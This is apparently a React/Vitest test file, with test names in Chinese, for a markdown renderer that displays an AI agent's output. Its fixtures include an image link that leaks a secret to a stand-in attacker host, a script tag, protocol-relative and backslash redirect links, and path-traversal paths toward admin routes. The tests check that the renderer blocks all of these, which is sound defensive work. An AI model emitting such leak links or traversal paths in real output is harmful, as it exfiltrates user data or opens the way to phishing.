import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { I18nProvider } from '@/lib/i18n'
import { AgentMarkdown, isSafeInternalSiteHref, isSafeLocalMediaUrl } from './agent-markdown'

describe('AgentMarkdown 安全渲染', () => {
  it('直接渲染站内 /media/<id> 图片，拦截外部未知域名图片以防外泄', () => {
    const markdown = [
      '推荐这张站内配图：',
      '',
      '![quiet-geometry](/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201)',
      '',
      '恶意外链图片不应该自动加载：',
      '',
      '![leak](https://evil.example/track?secret=draft)',
      '',
      '<script>alert(1)</script>',
    ].join('\n')

    const { container } = render(<AgentMarkdown source={markdown} />)

    const images = container.querySelectorAll('img')
    expect(images).toHaveLength(1)
    expect(images[0].getAttribute('src')).toBe('/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')
    expect(images[0].getAttribute('alt')).toBe('quiet-geometry')
    expect(screen.getByText('External image blocked: leak')).toBeDefined()
    expect(container.querySelector('script')).toBeNull()
  })

  it('中文环境下外链图片拦截提示使用双语词典文案', () => {
    render(
      <I18nProvider locale="zh" preference="zh">
        <AgentMarkdown source="![恶意探测像素](https://evil.example/track)" />
      </I18nProvider>,
    )

    expect(screen.getByText('已拦截外链图片：恶意探测像素')).toBeDefined()
  })

  it('校验站内媒体路径，拒绝双斜杠和路径穿越', () => {
    expect(isSafeLocalMediaUrl('/media/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')).toBe(true)
    expect(isSafeLocalMediaUrl('//evil.example/media/1')).toBe(false)
    expect(isSafeLocalMediaUrl('/media/../secret')).toBe(false)
    expect(isSafeLocalMediaUrl('https://evil.example/a.png')).toBe(false)
  })

  it('站内文章标准 Markdown 链接走站内导航，外链保持新标签页安全属性，不安全路径降级为纯文本', () => {
    expect(isSafeInternalSiteHref('/blog/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')).toBe(true)
    expect(isSafeInternalSiteHref('/gallery')).toBe(true)
    expect(isSafeInternalSiteHref('/search?q=cache')).toBe(true)
    expect(isSafeInternalSiteHref('//evil.example/blog/1')).toBe(false)
    expect(isSafeInternalSiteHref('/\\evil.example')).toBe(false)
    expect(isSafeInternalSiteHref('/\t/evil.example')).toBe(false)
    expect(isSafeInternalSiteHref('/api')).toBe(false)
    expect(isSafeInternalSiteHref('/api/admin/agent')).toBe(false)
    expect(isSafeInternalSiteHref('/blog/../api/admin/agent')).toBe(false)
    expect(isSafeInternalSiteHref('/admin/posts/123')).toBe(false)
    expect(isSafeInternalSiteHref('/media/123')).toBe(false)

    const markdown = [
      '可参考 [架构复盘](/blog/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201) 或 [外部文档](https://example.com/docs)，',
      '拦截 [协议相对跳转](//evil.example/phish)、[反斜杠跳转](/\\evil.example) 与 [管理端穿越](/blog/../admin/posts/1)。',
    ].join('\n')

    render(<AgentMarkdown source={markdown} streaming />)

    const internalLink = screen.getByRole('link', { name: '架构复盘' })
    expect(internalLink.getAttribute('href')).toBe('/blog/b9f4e210-3c78-4a1e-8e52-1a4f7c9d2201')
    expect(internalLink.getAttribute('target')).toBeNull()

    const externalLink = screen.getByRole('link', { name: '外部文档' })
    expect(externalLink.getAttribute('href')).toBe('https://example.com/docs')
    expect(externalLink.getAttribute('target')).toBe('_blank')
    expect(externalLink.getAttribute('rel')).toBe('noopener noreferrer')

    expect(screen.queryByRole('link', { name: '协议相对跳转' })).toBeNull()
    expect(screen.queryByRole('link', { name: '反斜杠跳转' })).toBeNull()
    expect(screen.queryByRole('link', { name: '管理端穿越' })).toBeNull()
    expect(screen.getByText('协议相对跳转')).toBeDefined()
  })
})
